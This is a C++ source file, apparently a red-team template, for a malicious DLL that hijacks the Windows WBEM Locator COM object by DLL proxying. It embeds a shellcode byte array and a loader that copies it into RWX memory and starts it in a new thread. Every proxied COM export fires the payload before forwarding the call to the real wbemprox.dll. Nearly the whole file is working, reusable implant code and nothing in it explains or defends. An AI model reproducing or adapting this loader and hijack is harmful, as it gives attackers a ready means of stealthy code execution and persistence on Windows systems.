//
// This is an example of DLL boilerplate that will hijack 
// WBEM Locator, {4590F811-1D3A-11D0-891F-00AA004B2E24} COM object.
//
// This COM object is instantiated for instance by `getmac` command in Windows system.
//

#define WIN32_LEAN_AND_MEAN
#include <windows.h>

#define GLOBAL_MUTEX_NAME   "COM_HIJACK_SINGLE_INSTANCE"
#define TARGET_DLL          "C:\\Windows\\System32\\wbem\\wbemprox.dll"


bool CheckSingleInstance();


//
// =============================================================
// MALWARE
//

void LaunchMyShellcode()
{
    if(!CheckSingleInstance())
    {
        return;
    }

    //
    // Just a very simple shellcode loader example...
    //

    const unsigned char shellcode[] = {
        0xfc,0x48,0x83,0xe4,0xf0,0xe8,0xc0,0x00,0x00,0x00,0x41,0x51,0x41,0x50,0x52,0x51,
        0x56,0x48,0x31,0xd2,0x65,0x48,0x8b,0x52,0x60,0x48,0x8b,0x52,0x18,0x48,0x8b,0x52,
        0x20,0x48,0x8b,0x72,0x50,0x48,0x0f,0xb7,0x4a,0x4a,0x4d,0x31,0xc9,0x48,0x31,0xc0,
        0xac,0x3c,0x61,0x7c,0x02,0x2c,0x20,0x41,0xc1,0xc9,0x0d,0x41,0x01,0xc1,0xe2,0xed,
        0x52,0x41,0x51,0x48,0x8b,0x52,0x20,0x8b,0x42,0x3c,0x48,0x01,0xd0,0x8b,0x80,0x88,
        0x00,0x00,0x00,0x48,0x85,0xc0,0x74,0x67,0x48,0x01,0xd0,0x50,0x8b,0x48,0x18,0x44,
        0x8b,0x40,0x20,0x49,0x01,0xd0,0xe3,0x56,0x48,0xff,0xc9,0x41,0x8b,0x34,0x88,0x48,
        0x01,0xd6,0x4d,0x31,0xc9,0x48,0x31,0xc0,0xac,0x41,0xc1,0xc9,0x0d,0x41,0x01,0xc1,
        0x38,0xe0,0x75,0xf1,0x4c,0x03,0x4c,0x24,0x08,0x45,0x39,0xd1,0x75,0xd8,0x58,0x44,
        0x8b,0x40,0x24,0x49,0x01,0xd0,0x66,0x41,0x8b,0x0c,0x48,0x44,0x8b,0x40,0x1c,0x49,
        0x01,0xd0,0x41,0x8b,0x04,0x88,0x48,0x01,0xd0,0x41,0x58,0x41,0x58,0x5e,0x59,0x5a,
        0x41,0x58,0x41,0x59,0x41,0x5a,0x48,0x83,0xec,0x20,0x41,0x52,0xff,0xe0,0x58,0x41,
        0x59,0x5a,0x48,0x8b,0x12,0xe9,0x57,0xff,0xff,0xff,0x5d,0x48,0xba,0x01,0x00,0x00,
        0x00,0x00,0x00,0x00,0x00,0x48,0x8d,0x8d,0x01,0x01,0x00,0x00,0x41,0xba,0x31,0x8b,
        0x6f,0x87,0xff,0xd5,0xbb,0xe0,0x1d,0x2a,0x0a,0x41,0xba,0xa6,0x95,0xbd,0x9d,0xff,
        0xd5,0x48,0x83,0xc4,0x28,0x3c,0x06,0x7c,0x0a,0x80,0xfb,0xe0,0x75,0x05,0xbb,0x47,
        0x13,0x72,0x6f,0x6a,0x00,0x59,0x41,0x89,0xda,0xff,0xd5,0x63,0x61,0x6c,0x63,0x00
    };

    const size_t shellcodeSize = sizeof(shellcode);

    LPVOID memory = VirtualAlloc(
        NULL,
        shellcodeSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE          // mind RWX
    );

    if (memory == NULL) 
    {
        return;
    }

    memcpy(memory, shellcode, shellcodeSize);

    HANDLE thread = CreateThread(
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)memory,
        NULL,
        0,
        NULL
    );

    if (thread == NULL) {
        VirtualFree(memory, 0, MEM_RELEASE);
        return;
    }

    WaitForSingleObject(thread, INFINITE);

    CloseHandle(thread);
    VirtualFree(memory, 0, MEM_RELEASE);
}


//
// =============================================================
// COM EXPORTS
//

extern "C" 
{
    __declspec(dllexport) HRESULT STDAPICALLTYPE DllCanUnloadNow(void)
    {
        //
        // This pattern below is known as DLL Proxying.
        //
        // 0. We export a method named like an export we want to hijack.
        // 1. First we run our malware
        // 2. Then whenever our hijacked exported function gets called, we'll load up (LoadLibraryA)
        //    DLL that originally implemented that method 
        // 3. Then we call requested API with all the parameters provided by the callee.
        // 4. Then we return obtained return value.
        //
        // It's basically a concept known as Man-in-the-Middle or API Hooking.
        // Thanks to DLL Proxying, we do not resort on invoking our malware from DllMain.
        //

        LaunchMyShellcode();

        HMODULE proxiedDll = LoadLibraryA(TARGET_DLL);
        
        if (proxiedDll)
        {
            typedef HRESULT (STDAPICALLTYPE *funcType)(void);
            funcType func = (funcType)GetProcAddress(proxiedDll, "DllCanUnloadNow");
            if (func)
            {
                return func();
            }
        }
        return S_FALSE;
    }

    __declspec(dllexport) HRESULT STDAPICALLTYPE DllGetClassObject(LPVOID rclsid, LPVOID riid, LPVOID* ppv)
    {
        LaunchMyShellcode();

        HMODULE proxiedDll = LoadLibraryA(TARGET_DLL);
        
        if (proxiedDll)
        {
            typedef HRESULT (STDAPICALLTYPE *funcType)(LPVOID, LPVOID, LPVOID*);
            funcType func = (funcType)GetProcAddress(proxiedDll, "DllGetClassObject");
            if (func)
            {
                return func(rclsid, riid, ppv);
            }
        }
        return CLASS_E_CLASSNOTAVAILABLE;
    }

    __declspec(dllexport) HRESULT STDAPICALLTYPE DllRegisterServer(void)
    {
        LaunchMyShellcode();

        HMODULE proxiedDll = LoadLibraryA(TARGET_DLL);
        
        if (proxiedDll)
        {
            typedef HRESULT (STDAPICALLTYPE *funcType)(void);
            funcType func = (funcType)GetProcAddress(proxiedDll, "DllRegisterServer");
            if (func)
            {
                return func();
            }
        }
        return E_FAIL;
    }

    __declspec(dllexport) HRESULT STDAPICALLTYPE DllUnregisterServer(void)
    {
        LaunchMyShellcode();

        HMODULE proxiedDll = LoadLibraryA(TARGET_DLL);
        
        if (proxiedDll)
        {
            typedef HRESULT (STDAPICALLTYPE *funcType)(void);
            funcType func = (funcType)GetProcAddress(proxiedDll, "DllUnregisterServer");
            if (func)
            {
                return func();
            }
        }
        return E_FAIL;
    }
}


//
// =============================================================
// CORE
//

bool CheckSingleInstance()
{
    HANDLE mutex = CreateMutexA(NULL, TRUE, "Global\\" GLOBAL_MUTEX_NAME);
    if (mutex == NULL || GetLastError() == ERROR_ALREADY_EXISTS)
    {
        if (mutex)
        {
            CloseHandle(mutex);
        }
        return false;
    }
    return true;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD dwReason, LPVOID lpReserved)
{
    //
    // See how we DO NOT run anything from DllMain.
    // Instead our malware runs from specific DLL exports that proxy their execution over to the original exports.
    //

    return TRUE;
}
